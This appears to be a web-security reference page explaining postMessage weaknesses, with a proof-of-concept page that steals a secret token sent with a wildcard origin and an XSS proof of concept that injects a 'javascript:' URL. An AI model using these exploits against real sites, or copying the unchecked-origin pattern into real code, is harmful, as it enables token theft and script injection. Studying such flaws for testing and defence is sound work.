### Secret token leakage

Webpage that has this code where `token` contains a secret token or access code:

```javascript
var token = "secret";
window.opener.postMessage(token, '*');
```

Because there're no origin checks and they're sending the value of `token` wherever `window.opener` points to, the value could be leaked by opening the victim webpage from attackers domain and listening for events on the attacker's side:

```html
<html>
<head>
    <title>PoC</title>
    <script>
    function listener(event) {
        document.getElementById("message").innerHTML = "Your secret token is " + event.data.token;
    }
    if (window.addEventListener){
        addEventListener("message", listener, false);
    } else {
        attachEvent("onmessage", listener);
    }
    </script>
</head>
<body>
    <a href="#" onclick="window.open('https://victim.tld/endpoint')">Click me!</a>
    <div id="message"></div>
</body>


```

### XSS via postMessage

Let's suppose that the page renders JSON encoded received messages content in an HTML attribute context. For example message `{"origin": "hello"}` turns into `<a href="hello">Go to previous page</a>`, then the exploit would be:

```html
<a href="#" onclick="xss()">click me</a>
<script>
function xss() {
    var win = window.open('https://victim.tld/endpoint', '_blank');
    setTimeout(function() {
        win.postMessage('{"origin": "javascript:alert(1)"}', '*');
    }, 1000);
}
</script>
```

> This page was compiled by the help of Ron Chan's research at https://ngailong.wordpress.com/2018/02/13/the-mystery-of-postmessage/